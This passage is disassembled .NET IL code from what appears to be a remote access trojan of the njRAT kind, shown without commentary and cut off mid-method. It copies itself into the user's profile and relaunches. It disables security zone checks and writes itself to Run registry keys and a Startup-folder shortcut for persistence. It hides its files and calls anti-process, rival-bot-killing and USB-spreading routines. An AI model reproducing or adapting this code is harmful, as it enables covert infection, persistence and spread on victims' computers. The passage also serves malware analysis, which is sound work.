      IL_0412:  call       string [mscorlib]System.String::Concat(string,
                                                                  string)
      IL_0417:  ldc.i4.0
      IL_0418:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::CreateSubKey(string,
                                                                                                                                    valuetype [mscorlib]Microsoft.Win32.RegistryKeyPermissionCheck)
      IL_041d:  callvirt   instance string[] [mscorlib]Microsoft.Win32.RegistryKey::GetValueNames()
      IL_0422:  stloc.s    V_26
      IL_0424:  ldc.i4.0
      IL_0425:  stloc.s    V_27
      IL_0427:  br.s       IL_0458

      IL_0429:  ldloc.s    V_26
      IL_042b:  ldloc.s    V_27
      IL_042d:  ldelem.ref
      IL_042e:  stloc.s    str4
      IL_0430:  ldloc.s    str4
      IL_0432:  callvirt   instance int32 [mscorlib]System.String::get_Length()
      IL_0437:  ldc.i4.s   32
      IL_0439:  ceq
      IL_043b:  stloc.s    V_28
      IL_043d:  ldloc.s    V_28
      IL_043f:  brfalse.s  IL_0450

      IL_0441:  ldloc.2
      IL_0442:  ldloc.s    str4
      IL_0444:  ldstr      ","
      IL_0449:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_044e:  stloc.2
      IL_044f:  nop
      IL_0450:  nop
      IL_0451:  nop
      IL_0452:  ldloc.s    V_27
      IL_0454:  ldc.i4.1
      IL_0455:  add.ovf
      IL_0456:  stloc.s    V_27
      IL_0458:  ldloc.s    V_27
      IL_045a:  ldloc.s    V_26
      IL_045c:  ldlen
      IL_045d:  conv.i4
      IL_045e:  clt
      IL_0460:  stloc.s    V_29
      IL_0462:  ldloc.s    V_29
      IL_0464:  brtrue.s   IL_0429

      IL_0466:  leave.s    IL_048a

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0468:  dup
      IL_0469:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_046e:  stloc.s    exception15
      IL_0470:  nop
      IL_0471:  ldloc.s    exception15
      IL_0473:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0478:  nop
      IL_0479:  ldloc.s    exception15
      IL_047b:  stloc.s    exception8
      IL_047d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0482:  nop
      IL_0483:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0488:  leave.s    IL_048a

    }  // end handler
    IL_048a:  nop
    IL_048b:  ldloc.1
    IL_048c:  ldloc.2
    IL_048d:  call       string [mscorlib]System.String::Concat(string,
                                                                string)
    IL_0492:  stloc.0
    IL_0493:  br.s       IL_0495

    IL_0495:  ldloc.0
    IL_0496:  ret
  } // end of method OK::inf

  .method public static void  INS() cil managed noinlining nooptimization
  {
    // Code size       1133 (0x46d)
    .maxstack  8
    .locals init ([0] bool V_0,
             [1] class [mscorlib]System.IO.FileStream 'stream',
             [2] uint8[] 'array',
             [3] bool V_3,
             [4] class [mscorlib]System.Exception exception1,
             [5] class [mscorlib]System.Exception exception,
             [6] class [mscorlib]System.Exception exception7,
             [7] class [mscorlib]System.Exception exception2,
             [8] bool V_8,
             [9] class [mscorlib]System.Exception exception9,
             [10] class [mscorlib]System.Exception exception4,
             [11] class [mscorlib]System.Exception exception10,
             [12] class [mscorlib]System.Exception exception5,
             [13] bool V_13,
             [14] string newRG,
             [15] string lnkName,
             [16] string install,
             [17] string dest,
             [18] bool V_18,
             [19] bool V_19,
             [20] object writer,
             [21] bool V_21,
             [22] class [mscorlib]System.Exception exception11,
             [23] class [mscorlib]System.Exception exception6)
    IL_0000:  nop
    IL_0001:  ldc.i4     0x3e8
    IL_0006:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
    IL_000b:  nop
    IL_000c:  ldsfld     bool j.OK::Idr
    IL_0011:  brfalse.s  IL_004a

    IL_0013:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
    IL_0018:  ldsfld     string j.OK::DR
    IL_001d:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Environ(string)
    IL_0022:  callvirt   instance string [mscorlib]System.String::ToLower()
    IL_0027:  ldstr      "\\"
    IL_002c:  ldsfld     string j.OK::EXE
    IL_0031:  callvirt   instance string [mscorlib]System.String::ToLower()
    IL_0036:  call       string [mscorlib]System.String::Concat(string,
                                                                string,
                                                                string)
    IL_003b:  newobj     instance void [mscorlib]System.IO.FileInfo::.ctor(string)
    IL_0040:  call       bool j.OK::CompDir(class [mscorlib]System.IO.FileInfo,
                                            class [mscorlib]System.IO.FileInfo)
    IL_0045:  ldc.i4.0
    IL_0046:  ceq
    IL_0048:  br.s       IL_004b

    IL_004a:  ldc.i4.0
    IL_004b:  stloc.0
    IL_004c:  ldloc.0
    IL_004d:  brfalse    IL_0145

    .try
    {
      IL_0052:  nop
      IL_0053:  ldsfld     string j.OK::DR
      IL_0058:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Environ(string)
      IL_005d:  ldstr      "\\"
      IL_0062:  ldsfld     string j.OK::EXE
      IL_0067:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_006c:  call       bool [mscorlib]System.IO.File::Exists(string)
      IL_0071:  stloc.3
      IL_0072:  ldloc.3
      IL_0073:  brfalse.s  IL_0095

      IL_0075:  ldsfld     string j.OK::DR
      IL_007a:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Environ(string)
      IL_007f:  ldstr      "\\"
      IL_0084:  ldsfld     string j.OK::EXE
      IL_0089:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_008e:  call       void [mscorlib]System.IO.File::Delete(string)
      IL_0093:  nop
      IL_0094:  nop
      IL_0095:  nop
      IL_0096:  ldsfld     string j.OK::DR
      IL_009b:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Environ(string)
      IL_00a0:  ldstr      "\\"
      IL_00a5:  ldsfld     string j.OK::EXE
      IL_00aa:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_00af:  ldc.i4.1
      IL_00b0:  newobj     instance void [mscorlib]System.IO.FileStream::.ctor(string,
                                                                               valuetype [mscorlib]System.IO.FileMode)
      IL_00b5:  stloc.1
      IL_00b6:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_00bb:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
      IL_00c0:  call       uint8[] [mscorlib]System.IO.File::ReadAllBytes(string)
      IL_00c5:  stloc.2
      IL_00c6:  ldloc.1
      IL_00c7:  ldloc.2
      IL_00c8:  ldc.i4.0
      IL_00c9:  ldloc.2
      IL_00ca:  ldlen
      IL_00cb:  conv.i4
      IL_00cc:  callvirt   instance void [mscorlib]System.IO.FileStream::Write(uint8[],
                                                                               int32,
                                                                               int32)
      IL_00d1:  nop
      IL_00d2:  ldloc.1
      IL_00d3:  callvirt   instance void [mscorlib]System.IO.FileStream::Flush()
      IL_00d8:  nop
      IL_00d9:  ldloc.1
      IL_00da:  callvirt   instance void [mscorlib]System.IO.Stream::Close()
      IL_00df:  nop
      IL_00e0:  ldsfld     string j.OK::DR
      IL_00e5:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.Interaction::Environ(string)
      IL_00ea:  ldstr      "\\"
      IL_00ef:  ldsfld     string j.OK::EXE
      IL_00f4:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_00f9:  newobj     instance void [mscorlib]System.IO.FileInfo::.ctor(string)
      IL_00fe:  stsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_0103:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_0108:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
      IL_010d:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::Start(string)
      IL_0112:  pop
      IL_0113:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
      IL_0118:  nop
      IL_0119:  leave.s    IL_0143

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_011b:  dup
      IL_011c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0121:  stloc.s    exception1
      IL_0123:  nop
      IL_0124:  ldloc.s    exception1
      IL_0126:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_012b:  nop
      IL_012c:  ldloc.s    exception1
      IL_012e:  stloc.s    exception
      IL_0130:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::EndApp()
      IL_0135:  nop
      IL_0136:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_013b:  nop
      IL_013c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0141:  leave.s    IL_0143

    }  // end handler
    IL_0143:  nop
    IL_0144:  nop
    IL_0145:  nop
    .try
    {
      IL_0146:  nop
      IL_0147:  ldstr      "SEE_MASK_NOZONECHECKS"
      IL_014c:  ldstr      "1"
      IL_0151:  ldc.i4.1
      IL_0152:  call       void [mscorlib]System.Environment::SetEnvironmentVariable(string,
                                                                                     string,
                                                                                     valuetype [mscorlib]System.EnvironmentVariableTarget)
      IL_0157:  nop
      IL_0158:  leave.s    IL_017c

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_015a:  dup
      IL_015b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0160:  stloc.s    exception7
      IL_0162:  nop
      IL_0163:  ldloc.s    exception7
      IL_0165:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_016a:  nop
      IL_016b:  ldloc.s    exception7
      IL_016d:  stloc.s    exception2
      IL_016f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0174:  nop
      IL_0175:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_017a:  leave.s    IL_017c

    }  // end handler
    IL_017c:  nop
    IL_017d:  ldsfld     bool j.OK::Isu
    IL_0182:  stloc.s    V_8
    IL_0184:  ldloc.s    V_8
    IL_0186:  brfalse    IL_0254

    .try
    {
      IL_018b:  nop
      IL_018c:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_0191:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_0196:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_CurrentUser()
      IL_019b:  ldsfld     string j.OK::sf
      IL_01a0:  ldc.i4.1
      IL_01a1:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_01a6:  ldsfld     string j.OK::RG
      IL_01ab:  ldstr      "\""
      IL_01b0:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_01b5:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
      IL_01ba:  ldstr      "\" .."
      IL_01bf:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_01c4:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::SetValue(string,
                                                                                         object)
      IL_01c9:  nop
      IL_01ca:  leave.s    IL_01ee

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_01cc:  dup
      IL_01cd:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01d2:  stloc.s    exception9
      IL_01d4:  nop
      IL_01d5:  ldloc.s    exception9
      IL_01d7:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01dc:  nop
      IL_01dd:  ldloc.s    exception9
      IL_01df:  stloc.s    exception4
      IL_01e1:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01e6:  nop
      IL_01e7:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_01ec:  leave.s    IL_01ee

    }  // end handler
    IL_01ee:  nop
    .try
    {
      IL_01ef:  nop
      IL_01f0:  ldsfld     class [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.Computer j.OK::F
      IL_01f5:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_Registry()
      IL_01fa:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.RegistryProxy::get_LocalMachine()
      IL_01ff:  ldsfld     string j.OK::sf
      IL_0204:  ldc.i4.1
      IL_0205:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_020a:  ldsfld     string j.OK::RG
      IL_020f:  ldstr      "\""
      IL_0214:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_0219:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
      IL_021e:  ldstr      "\" .."
      IL_0223:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0228:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::SetValue(string,
                                                                                         object)
      IL_022d:  nop
      IL_022e:  leave.s    IL_0252

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0230:  dup
      IL_0231:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0236:  stloc.s    exception10
      IL_0238:  nop
      IL_0239:  ldloc.s    exception10
      IL_023b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0240:  nop
      IL_0241:  ldloc.s    exception10
      IL_0243:  stloc.s    exception5
      IL_0245:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_024a:  nop
      IL_024b:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0250:  leave.s    IL_0252

    }  // end handler
    IL_0252:  nop
    IL_0253:  nop
    IL_0254:  nop
    IL_0255:  ldsfld     bool j.OK::IsF
    IL_025a:  stloc.s    V_13
    IL_025c:  ldloc.s    V_13
    IL_025e:  brfalse    IL_046b

    .try
    {
      IL_0263:  nop
      IL_0264:  ldc.i4.7
      IL_0265:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_026a:  ldstr      "\\"
      IL_026f:  ldsfld     string j.OK::RG
      IL_0274:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0279:  call       bool [mscorlib]System.IO.File::Exists(string)
      IL_027e:  stloc.s    V_18
      IL_0280:  ldloc.s    V_18
      IL_0282:  brfalse.s  IL_02a0

      IL_0284:  ldc.i4.7
      IL_0285:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_028a:  ldstr      "\\"
      IL_028f:  ldsfld     string j.OK::RG
      IL_0294:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_0299:  call       void [mscorlib]System.IO.File::Delete(string)
      IL_029e:  nop
      IL_029f:  nop
      IL_02a0:  nop
      IL_02a1:  ldsfld     class [mscorlib]System.IO.FileInfo j.OK::LO
      IL_02a6:  callvirt   instance string [mscorlib]System.IO.FileSystemInfo::get_FullName()
      IL_02ab:  ldc.i4.7
      IL_02ac:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_02b1:  ldstr      "\\"
      IL_02b6:  ldsfld     string j.OK::RG
      IL_02bb:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_02c0:  ldc.i4.1
      IL_02c1:  call       void [mscorlib]System.IO.File::Copy(string,
                                                               string,
                                                               bool)
      IL_02c6:  nop
      IL_02c7:  ldc.i4.7
      IL_02c8:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_02cd:  ldstr      "\\"
      IL_02d2:  ldsfld     string j.OK::RG
      IL_02d7:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_02dc:  call       string [mscorlib]System.IO.Path::GetFileNameWithoutExtension(string)
      IL_02e1:  stloc.s    newRG
      IL_02e3:  ldloc.s    newRG
      IL_02e5:  stloc.s    lnkName
      IL_02e7:  ldc.i4.7
      IL_02e8:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_02ed:  ldstr      "\\"
      IL_02f2:  ldloc.s    lnkName
      IL_02f4:  ldstr      ".url"
      IL_02f9:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string,
                                                                  string)
      IL_02fe:  call       bool [mscorlib]System.IO.File::Exists(string)
      IL_0303:  stloc.s    V_19
      IL_0305:  ldloc.s    V_19
      IL_0307:  brfalse.s  IL_0327

      IL_0309:  ldc.i4.7
      IL_030a:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_030f:  ldstr      "\\"
      IL_0314:  ldloc.s    lnkName
      IL_0316:  ldstr      ".url"
      IL_031b:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string,
                                                                  string)
      IL_0320:  call       void [mscorlib]System.IO.File::Delete(string)
      IL_0325:  nop
      IL_0326:  nop
      IL_0327:  nop
      IL_0328:  ldc.i4.7
      IL_0329:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_032e:  ldstr      "\\"
      IL_0333:  ldsfld     string j.OK::RG
      IL_0338:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string)
      IL_033d:  stloc.s    install
      IL_033f:  ldc.i4.7
      IL_0340:  call       string [mscorlib]System.Environment::GetFolderPath(valuetype [mscorlib]System.Environment/SpecialFolder)
      IL_0345:  stloc.s    dest
      IL_0347:  nop
      IL_0348:  ldloc.s    dest
      IL_034a:  ldstr      "\\"
      IL_034f:  ldloc.s    lnkName
      IL_0351:  ldstr      ".url"
      IL_0356:  call       string [mscorlib]System.String::Concat(string,
                                                                  string,
                                                                  string,
                                                                  string)
      IL_035b:  newobj     instance void [mscorlib]System.IO.StreamWriter::.ctor(string)
      IL_0360:  stloc.s    writer
      .try
      {
        IL_0362:  ldloc.s    install
        IL_0364:  ldc.i4.2
        IL_0365:  call       void [mscorlib]System.IO.File::SetAttributes(string,
                                                                          valuetype [mscorlib]System.IO.FileAttributes)
        IL_036a:  nop
        IL_036b:  ldloc.s    writer
        IL_036d:  ldnull
        IL_036e:  ldstr      "WriteLine"
        IL_0373:  ldc.i4.1
        IL_0374:  newarr     [mscorlib]System.Object
        IL_0379:  dup
        IL_037a:  ldc.i4.0
        IL_037b:  ldstr      "[InternetShortcut]"
        IL_0380:  stelem.ref
        IL_0381:  ldnull
        IL_0382:  ldnull
        IL_0383:  ldnull
        IL_0384:  ldc.i4.1
        IL_0385:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                           class [mscorlib]System.Type,
                                                                                                                           string,
                                                                                                                           object[],
                                                                                                                           string[],
                                                                                                                           class [mscorlib]System.Type[],
                                                                                                                           bool[],
                                                                                                                           bool)
        IL_038a:  pop
        IL_038b:  ldloc.s    writer
        IL_038d:  ldnull
        IL_038e:  ldstr      "WriteLine"
        IL_0393:  ldc.i4.1
        IL_0394:  newarr     [mscorlib]System.Object
        IL_0399:  dup
        IL_039a:  ldc.i4.0
        IL_039b:  ldstr      "URL=file:///"
        IL_03a0:  ldloc.s    install
        IL_03a2:  call       string [mscorlib]System.String::Concat(string,
                                                                    string)
        IL_03a7:  stelem.ref
        IL_03a8:  ldnull
        IL_03a9:  ldnull
        IL_03aa:  ldnull
        IL_03ab:  ldc.i4.1
        IL_03ac:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                           class [mscorlib]System.Type,
                                                                                                                           string,
                                                                                                                           object[],
                                                                                                                           string[],
                                                                                                                           class [mscorlib]System.Type[],
                                                                                                                           bool[],
                                                                                                                           bool)
        IL_03b1:  pop
        IL_03b2:  ldloc.s    writer
        IL_03b4:  ldnull
        IL_03b5:  ldstr      "WriteLine"
        IL_03ba:  ldc.i4.1
        IL_03bb:  newarr     [mscorlib]System.Object
        IL_03c0:  dup
        IL_03c1:  ldc.i4.0
        IL_03c2:  ldstr      "IconIndex=17"
        IL_03c7:  stelem.ref
        IL_03c8:  ldnull
        IL_03c9:  ldnull
        IL_03ca:  ldnull
        IL_03cb:  ldc.i4.1
        IL_03cc:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                           class [mscorlib]System.Type,
                                                                                                                           string,
                                                                                                                           object[],
                                                                                                                           string[],
                                                                                                                           class [mscorlib]System.Type[],
                                                                                                                           bool[],
                                                                                                                           bool)
        IL_03d1:  pop
        IL_03d2:  ldloc.s    writer
        IL_03d4:  ldnull
        IL_03d5:  ldstr      "WriteLine"
        IL_03da:  ldc.i4.1
        IL_03db:  newarr     [mscorlib]System.Object
        IL_03e0:  dup
        IL_03e1:  ldc.i4.0
        IL_03e2:  ldstr      "IconFile=C:\\Windows\\system32\\SHELL32.dll"
        IL_03e7:  stelem.ref
        IL_03e8:  ldnull
        IL_03e9:  ldnull
        IL_03ea:  ldnull
        IL_03eb:  ldc.i4.1
        IL_03ec:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                           class [mscorlib]System.Type,
                                                                                                                           string,
                                                                                                                           object[],
                                                                                                                           string[],
                                                                                                                           class [mscorlib]System.Type[],
                                                                                                                           bool[],
                                                                                                                           bool)
        IL_03f1:  pop
        IL_03f2:  ldloc.s    writer
        IL_03f4:  ldnull
        IL_03f5:  ldstr      "Flush"
        IL_03fa:  ldc.i4.0
        IL_03fb:  newarr     [mscorlib]System.Object
        IL_0400:  ldnull
        IL_0401:  ldnull
        IL_0402:  ldnull
        IL_0403:  ldc.i4.1
        IL_0404:  call       object [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.NewLateBinding::LateCall(object,
                                                                                                                           class [mscorlib]System.Type,
                                                                                                                           string,
                                                                                                                           object[],
                                                                                                                           string[],
                                                                                                                           class [mscorlib]System.Type[],
                                                                                                                           bool[],
                                                                                                                           bool)
        IL_0409:  pop
        IL_040a:  leave.s    IL_041f

      }  // end .try
      finally
      {
        IL_040c:  nop
        IL_040d:  ldloc.s    writer
        IL_040f:  brfalse.s  IL_041e

        IL_0411:  ldloc.s    writer
        IL_0413:  castclass  [mscorlib]System.IDisposable
        IL_0418:  callvirt   instance void [mscorlib]System.IDisposable::Dispose()
        IL_041d:  nop
        IL_041e:  endfinally
      }  // end handler
      IL_041f:  ldsfld     bool j.OK::HIDE_ME
      IL_0424:  box        [mscorlib]System.Boolean
      IL_0429:  call       bool [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToBoolean(object)
      IL_042e:  stloc.s    V_21
      IL_0430:  ldloc.s    V_21
      IL_0432:  brfalse.s  IL_0443

      IL_0434:  call       string [System.Windows.Forms]System.Windows.Forms.Application::get_ExecutablePath()
      IL_0439:  ldc.i4.2
      IL_043a:  call       void [mscorlib]System.IO.File::SetAttributes(string,
                                                                        valuetype [mscorlib]System.IO.FileAttributes)
      IL_043f:  nop
      IL_0440:  nop
      IL_0441:  br.s       IL_0445

      IL_0443:  nop
      IL_0444:  nop
      IL_0445:  leave.s    IL_0469

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0447:  dup
      IL_0448:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_044d:  stloc.s    exception11
      IL_044f:  nop
      IL_0450:  ldloc.s    exception11
      IL_0452:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0457:  nop
      IL_0458:  ldloc.s    exception11
      IL_045a:  stloc.s    exception6
      IL_045c:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0461:  nop
      IL_0462:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0467:  leave.s    IL_0469

    }  // end handler
    IL_0469:  nop
    IL_046a:  nop
    IL_046b:  nop
    IL_046c:  ret
  } // end of method OK::INS

  .method public static void  ko() cil managed noinlining nooptimization
  {
    // Code size       1212 (0x4bc)
    .maxstack  5
    .locals init ([0] bool createdNew,
             [1] class [mscorlib]System.Threading.Thread s,
             [2] int32 num,
             [3] string str,
             [4] bool V_4,
             [5] bool V_5,
             [6] bool V_6,
             [7] bool V_7,
             [8] bool V_8,
             [9] class [mscorlib]System.Exception exception1,
             [10] class [mscorlib]System.Exception exception,
             [11] bool V_11,
             [12] bool V_12,
             [13] class [mscorlib]System.Threading.Thread m,
             [14] class [mscorlib]System.Exception exception8,
             [15] class [mscorlib]System.Exception exception2,
             [16] bool V_16,
             [17] class [mscorlib]System.Exception exception9,
             [18] class [mscorlib]System.Exception exception3,
             [19] bool V_19,
             [20] bool V_20,
             [21] class [mscorlib]System.Exception exception10,
             [22] class [mscorlib]System.Exception exception4,
             [23] bool V_23,
             [24] string str2,
             [25] bool V_25,
             [26] bool V_26,
             [27] bool V_27,
             [28] class [mscorlib]System.Exception exception11,
             [29] class [mscorlib]System.Exception exception5,
             [30] bool V_30,
             [31] class [mscorlib]System.Exception exception12,
             [32] class [mscorlib]System.Exception exception6,
             [33] class [mscorlib]System.Exception exception13,
             [34] class [mscorlib]System.Exception exception7,
             [35] bool V_35)
    IL_0000:  nop
    IL_0001:  ldsfld     string j.OK::SLP
    IL_0006:  call       float64 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToDouble(string)
    IL_000b:  ldc.r8     1000.
    IL_0014:  mul
    IL_0015:  call       float64 [mscorlib]System.Math::Round(float64)
    IL_001a:  call       float64 [mscorlib]System.Math::Round(float64)
    IL_001f:  call       float64 [mscorlib]System.Math::Round(float64)
    IL_0024:  conv.ovf.i4
    IL_0025:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
    IL_002a:  nop
    IL_002b:  ldsfld     bool j.OK::Anti_CH
    IL_0030:  stloc.s    V_4
    IL_0032:  ldloc.s    V_4
    IL_0034:  brfalse.s  IL_0050

    .try
    {
      IL_0036:  nop
      IL_0037:  call       void MyAntiProcess::Start()
      IL_003c:  nop
      IL_003d:  leave.s    IL_004c

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_003f:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0044:  nop
      IL_0045:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_004a:  leave.s    IL_004c

    }  // end handler
    IL_004c:  nop
    IL_004d:  nop
    IL_004e:  br.s       IL_0052

    IL_0050:  nop
    IL_0051:  nop
    IL_0052:  ldsfld     bool j.OK::BOT_KILL
    IL_0057:  stloc.s    V_5
    IL_0059:  ldloc.s    V_5
    IL_005b:  brfalse.s  IL_007f

    .try
    {
      IL_005d:  nop
      IL_005e:  call       void BotKillers::RunStandardBotKiller()
      IL_0063:  nop
      IL_0064:  ldc.i4.s   50
      IL_0066:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
      IL_006b:  nop
      IL_006c:  leave.s    IL_007b

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_006e:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0073:  nop
      IL_0074:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_0079:  leave.s    IL_007b

    }  // end handler
    IL_007b:  nop
    IL_007c:  nop
    IL_007d:  br.s       IL_0081

    IL_007f:  nop
    IL_0080:  nop
    IL_0081:  ldsfld     bool j.OK::USB_SP
    IL_0086:  stloc.s    V_6
    IL_0088:  ldloc.s    V_6
